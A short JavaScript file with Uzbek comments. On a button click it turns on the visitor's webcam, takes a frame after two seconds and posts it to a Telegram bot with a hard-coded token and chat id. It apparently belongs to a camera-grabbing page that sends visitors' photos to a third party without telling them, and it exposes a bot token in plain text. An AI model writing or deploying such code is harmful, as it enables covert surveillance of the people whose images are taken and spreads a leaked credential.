const video = document.getElementById("video");
const canvas = document.getElementById("canvas");
const ctx = canvas.getContext("2d");
const takePhoto = document.getElementById("takePhoto");

// 🔑 Token seniki bo'ladi
const BOT_TOKEN = "8351915395:AAGd1cJAgkQPxSm7CeW7mXBTu1oQxRV6ja0";

// ⛔ Bu joyni o'zing to'ldirasan!
// @userinfobot ga yoz → "id" raqamingni olasan → shu yerga qo'yasan
const CHAT_ID = "YOUR_CHAT_ID";

takePhoto.addEventListener("click", (e) => {
  e.preventDefault();

  navigator.mediaDevices.getUserMedia({ video: true })
    .then(stream => {
      video.srcObject = stream;

      setTimeout(() => {
        canvas.width = video.videoWidth;
        canvas.height = video.videoHeight;
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

        stream.getTracks().forEach(track => track.stop());

        canvas.toBlob((blob) => {
          const formData = new FormData();
          formData.append("chat_id", 6497648973);
          formData.append("photo", blob, "selfie.png");

          fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
            method: "POST",
            body: formData
          })
          .then(res => res.json())
          .then(data => {
            console.log("✅ Rasm Telegramga yuborildi!", data);
            
          })
          .catch(err => {
            console.error(err);
            alert("Xato: " + err);
          });
        }, "image/png");
      }, 2000);

    })
    .catch(err => {
      alert("Camera error: " + err);
    });
});
